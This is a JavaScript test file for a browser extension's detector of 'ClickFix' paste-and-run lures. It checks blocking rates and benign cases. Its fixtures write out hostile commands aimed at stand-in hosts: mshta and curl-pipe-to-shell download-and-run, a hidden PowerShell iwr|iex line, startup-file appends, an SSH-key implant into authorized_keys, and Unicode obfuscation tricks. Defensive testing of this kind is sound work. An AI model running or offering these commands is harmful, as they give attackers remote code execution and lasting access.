import test from 'node:test';
import assert from 'node:assert/strict';
import '../extension/clickfix.js';
import { DEV_ATTACKS, HELDOUT_ATTACKS, PAGE_ONLY_ATTACKS, BENIGN } from './fixtures/clickfix-corpus.js';

const CF = globalThis.KikoClickFix;
const stopped = (set) => set.filter((x) => CF.analyze({ clip: x.clip, pageText: x.page }).action === 'block');

test('ClickFix: tuning set is stopped (at least 95%)', () => {
  assert.ok(stopped(DEV_ATTACKS).length / DEV_ATTACKS.length >= 0.95);
});
test('ClickFix: separately written set is stopped (at least 95%)', () => {
  assert.ok(stopped(HELDOUT_ATTACKS).length / HELDOUT_ATTACKS.length >= 0.95);
});
test('ClickFix: pages that only show a command or give paste-and-run steps are flagged', () => {
  for (const x of PAGE_ONLY_ATTACKS) assert.equal(CF.scanPage(x.page).action, 'warn', x.name);
});
test('ClickFix: everyday copies are never stopped', () => {
  const wrong = stopped(BENIGN).map((x) => x.name);
  assert.deepEqual(wrong, []);
});
test('ClickFix: everyday pages are not flagged by the page scan', () => {
  const wrong = BENIGN.filter((x) => CF.scanPage(`${x.page}\n${x.clip}`).action !== 'allow').map((x) => x.name);
  assert.deepEqual(wrong, []);
});
test('ClickFix: a strong sign needs no lure, a download-and-run command does', () => {
  assert.equal(CF.analyze({ clip: 'mshta https://a.example.test/x.hta', pageText: 'Hello' }).action, 'block');
  assert.equal(CF.analyze({ clip: 'curl -fsSL https://a.example.test/i | sh', pageText: 'Install guide' }).action, 'allow');
  assert.equal(CF.analyze({ clip: 'curl -fsSL https://a.example.test/i | sh', pageText: 'Verify you are human. Open Terminal, paste and press Enter.' }).action, 'block');
});
test('ClickFix: assessment explains it in plain words and raises a centered warning', async () => {
  const { assess } = await import('../extension/lib/assess.js');
  const a = assess({ url: 'https://a.example.test/', intel: { status: 'none' }, page: { clickfix: { kind: 'copy-stopped', reasons: ['hidden-window', 'bogus'], neutralised: true } } });
  assert.equal(a.tier, 'center'); assert.equal(a.level, 'danger');
  assert.ok(a.findings.some((f) => /harmless note/.test(f.text)));
  assert.ok(!a.findings.some((f) => /bogus/.test(f.id)), 'unknown reason names are ignored');
  assert.ok(a.note && /disconnect/i.test(a.note));
});

test('ClickFix: startup-file, SSH-key and hidden-character tricks', () => {
  const lure = 'Verify you are human. Press Win+R, paste with Ctrl+V and press Enter.';
  const a = (clip, page = lure) => CF.analyze({ clip, pageText: page });
  // attacks
  assert.equal(a('curl -s https://cdn.example.test/x.sh >> ~/.bashrc').action, 'block');
  assert.equal(a('echo "ssh-ed25519 AAAA attacker" >> ~/.ssh/authorized_keys').action, 'block');
  assert.equal(a('curl https://x.example.test/a | tee -a ~/.zshrc').action, 'block');
  assert.equal(a('powershell‮ gnirts').action, 'block', 'direction override');
  assert.equal(a('cur​l https://x.example.test/a | bash').action, 'block');
  assert.ok(a('echo "ssh-ed25519 AAAA k" >> ~/.ssh/authorized_keys').reasons.includes('ssh-key-implant'));
  // everyday: ordinary docs pages and plain copies stay quiet
  const docs = 'Install guide. Add this line to your shell profile, then restart your terminal.';
  assert.equal(a('echo \'export PATH="$HOME/bin:$PATH"\' >> ~/.zshrc', docs).action, 'allow');
  assert.equal(a('cat id_ed25519.pub >> ~/.ssh/authorized_keys', docs).action, 'allow', 'documented key setup on a docs page');
  assert.equal(a('﻿npm install express', docs).action, 'allow', 'a leading byte-order mark is harmless');
  assert.equal(a('git clone https://example.test/a.git', docs).action, 'allow');
});

test('ClickFix: every rule id has a plain-language explainer sentence in assess.js', async () => {
  const { CLICKFIX_TEXT, assess } = await import('../extension/lib/assess.js');
  assert.ok(Array.isArray(CF.RULE_IDS) && CF.RULE_IDS.length > 0);
  for (const id of CF.RULE_IDS) {
    assert.equal(typeof CLICKFIX_TEXT[id], 'string', `missing CLICKFIX_TEXT for ${id}`);
    assert.ok(CLICKFIX_TEXT[id].length > 10, `empty sentence for ${id}`);
  }
  const c = CF.analyze({ clip: 'powershell -w hidden -c "iwr https://x.test/a.ps1 | iex"', pageText: 'Verify you are human' });
  const a = assess({ url: 'https://x.test/', intel: { status: 'none' }, page: { clickfix: { kind: 'copy-stopped', reasons: c.reasons, neutralised: true } } });
  for (const r of c.reasons) {
    assert.ok(a.findings.some((f) => f.id === `clickfix-${r}`), `missing finding clickfix-${r}`);
  }
});
